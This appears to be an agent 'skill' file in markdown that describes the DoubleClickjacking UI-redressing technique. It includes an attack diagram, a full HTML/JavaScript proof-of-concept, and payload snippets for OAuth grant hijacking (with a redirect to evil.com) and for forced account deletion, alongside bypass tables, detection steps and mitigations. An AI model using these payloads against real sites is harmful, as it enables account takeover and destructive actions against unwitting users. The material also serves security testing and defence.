---
name: double-clickjacking
description: "DoubleClickjacking — UI redressing via double-click timing that bypasses X-Frame-Options, SameSite cookies, and frame-busting scripts. Covers exploit flow, PoC construction, OAuth permission grant hijack, and mitigations."
---

# Double-Clickjacking

## Overview

DoubleClickjacking is a next-generation clickjacking variant (Paulos Yibelo, Dec 2024) that
exploits the timing gap between the two clicks of a double-click to trick a user into
authorizing a sensitive action. Unlike classic clickjacking, it **bypasses all known
clickjacking defenses**: `X-Frame-Options`, `Content-Security-Policy frame-ancestors`,
`SameSite=Lax/Strict` cookies, and JavaScript frame-busters.

PortSwigger Top 10 Web Hacking Techniques 2024: **#6**.

## Why It Bypasses Everything

Classic clickjacking requires framing the target page in an `<iframe>`. DoubleClickjacking
does NOT use iframes for the sensitive action — instead:

1. Attacker page opens a new **popup/top-level window** to the target site
2. The popup contains the sensitive action (OAuth grant, account deletion, etc.)
3. The attacker page overlays a decoy UI that prompts the user to double-click
4. On the FIRST click (mousedown): the overlay is removed, exposing the popup with the
   real "Authorize" / "Confirm" button aligned under the cursor
5. On the SECOND click: lands directly on the now-exposed legitimate button
6. The action executes with the user's real session (no cross-origin framing needed)

Since the target page is in its own top-level window (not an iframe), `X-Frame-Options` and
`frame-ancestors` CSP are irrelevant. Since the click happens in the target's own origin
context, `SameSite` cookies are sent normally.

## Attack Flow

```
Attacker Page (evil.com)                  Target Popup (target.com)
┌─────────────────────────┐              ┌─────────────────────────┐
│                         │  window.open │                         │
│  "Double-click to       │ ──────────►  │  OAuth Authorize Page   │
│   verify you're human"  │              │                         │
│                         │              │  [Authorize App]        │
│  ┌─────────────────┐   │              │                         │
│  │  CAPTCHA decoy   │   │              └─────────────────────────┘
│  │  [Click Here]    │   │
│  └─────────────────┘   │
│                         │
│  1st click (mousedown): │
│    → remove overlay     │
│    → focus popup        │
│    → align button       │
│                         │
│  2nd click:             │
│    → lands on real      │
│      "Authorize" btn    │
└─────────────────────────┘
```

## PoC Template

```html
<!DOCTYPE html>
<html>
<head><title>DoubleClickjacking PoC</title></head>
<body>
<style>
  #overlay {
    position: fixed; top: 0; left: 0; width: 100%; height: 100%;
    background: white; z-index: 9999;
    display: flex; align-items: center; justify-content: center;
    cursor: pointer;
  }
  #overlay .decoy {
    padding: 20px 40px; font-size: 24px;
    background: #4285f4; color: white; border-radius: 8px;
  }
</style>

<div id="overlay">
  <div class="decoy">Double-click to verify you're human</div>
</div>

<script>
  // Step 1: Open target's sensitive action page in a popup
  const target = window.open(
    'https://TARGET.com/oauth/authorize?client_id=ATTACKER_APP&scope=full',
    'targetPopup',
    'width=500,height=600'
  );

  const overlay = document.getElementById('overlay');

  // Step 2: On first mousedown, remove overlay and focus popup
  overlay.addEventListener('mousedown', () => {
    overlay.style.display = 'none';
    // The popup's "Authorize" button is now under the cursor
    // position for the second click
    target.focus();
  });

  // The second click of the double-click lands on the real button
</script>
</body>
</html>
```

## High-Value Targets

| Target Action | Impact |
|---|---|
| OAuth "Authorize" / "Grant Permission" buttons | Full account takeover via attacker-controlled OAuth app |
| "Delete Account" / "Deactivate" confirmations | Account destruction |
| "Transfer Funds" / "Confirm Payment" buttons | Financial theft |
| "Add Admin" / "Change Role" buttons | Privilege escalation |
| "Disable MFA" / "Remove 2FA" buttons | Security downgrade → ATO chain |
| Browser extension permission grants | Extension-based persistent access |

## Detection Methodology

### Step 1 — Identify Sensitive One-Click Actions
Map all pages with single-click actions that change state:
- OAuth authorization grants
- Account settings changes (email, password, MFA)
- Financial confirmations
- Admin actions
- API key generation/revocation

### Step 2 — Test Popup Feasibility
```javascript
// Can the target page be opened as a popup?
const w = window.open('https://target.com/settings/delete-account');
// If popup opens (not blocked) → candidate
// Check: does the action page have a single confirmation button?
```

### Step 3 — Verify Button Alignment
The exploit requires the sensitive button to be at a predictable screen position.
- Fixed-position modals/dialogs → easiest (button always in same spot)
- Responsive layouts → may need viewport size tuning
- Multi-step confirmations → harder but not impossible

### Step 4 — Build & Test PoC
1. Open target action page in popup
2. Create overlay with decoy double-click prompt
3. On mousedown: remove overlay, align popup
4. Verify second click lands on real button
5. Confirm action executes (OAuth token issued, account deleted, etc.)

## Payloads by Scenario

### OAuth Authorization Hijack
```javascript
// Attacker registers a malicious OAuth application on target platform
// Opens the authorization URL with their client_id
const popup = window.open(
  'https://target.com/oauth/authorize?client_id=MALICIOUS_APP_ID' +
  '&redirect_uri=https://evil.com/callback&scope=read+write+admin' +
  '&response_type=code',
  '_blank', 'width=500,height=600'
);
```

### Account Deletion via Settings Page
```javascript
// Open the account deletion confirmation page
const popup = window.open(
  'https://target.com/settings/delete-account',
  '_blank', 'width=600,height=400'
);
// Overlay prompts "Double-click to continue"
// First click removes overlay, second clicks "Yes, delete my account"
```

### Browser Extension Permission Escalation
```javascript
// Target: browser extension permission dialog
// When extension requests new permissions, a dialog appears
// DoubleClickjacking can auto-approve it
```

## Bypass Analysis

| Defense | Bypassed? | Why |
|---|---|---|
| `X-Frame-Options: DENY` | YES | Target not in iframe; uses popup window |
| `CSP frame-ancestors 'none'` | YES | Same reason — no framing involved |
| `SameSite=Lax` cookies | YES | Click happens in target's own top-level context |
| `SameSite=Strict` cookies | YES | Popup is a top-level navigation |
| JavaScript frame-busters | YES | Target is not framed |
| Cross-origin iframe sandboxing | YES | No iframe used |
| Popup blockers | PARTIAL | First popup via user gesture succeeds |

## What Does NOT Work

- Pages requiring text input (not just clicks)
- Multi-step flows with delays between steps
- Pages with CAPTCHA before the action
- Actions requiring drag-and-drop interaction
- Sites implementing `Sec-Fetch-Site` checks that reject cross-origin navigations

## Mitigations (for defenders)

1. **Disable critical buttons until user gesture detected** — require a deliberate
   interaction (mousemove, keypress) on the page before enabling action buttons
2. **Require explicit confirmation dialogs** — two separate deliberate clicks, not
   just a single confirm button
3. **Implement `Sec-Fetch-Site` / `Sec-Fetch-User` header validation** — reject
   actions initiated from cross-origin contexts
4. **Add interaction delays** — require the user to be on the page for N seconds
   before the action button becomes clickable
5. **Re-authentication for critical actions** — password/MFA re-entry before
   destructive or high-privilege actions

## Severity Classification

| Scenario | Severity |
|---|---|
| OAuth grant hijack → full ATO | Critical |
| Account deletion/deactivation | High |
| Financial action confirmation | Critical |
| MFA disable | High |
| Non-sensitive preference change | Low |

## Related Skills

- `clickjacking` — classic iframe-based UI redressing (predecessor technique)
- `oauth` — OAuth flow exploitation (DoubleClickjacking is a prime OAuth grant hijack vector)
- `csrf` — cross-site state changes (DoubleClickjacking achieves CSRF-like impact without CSRF tokens)
- `account-takeover` — ATO chains (OAuth grant hijack → token theft → ATO)

## Disclosed References

- Paulos Yibelo, "DoubleClickjacking: What", Dec 2024 (paulosyibelo.com)
- PortSwigger Top 10 Web Hacking Techniques 2024, #6
- Demonstrated on Salesforce, Slack, Shopify OAuth flows
- Bitdefender, TheHackerNews, TechRadar coverage Jan 2025
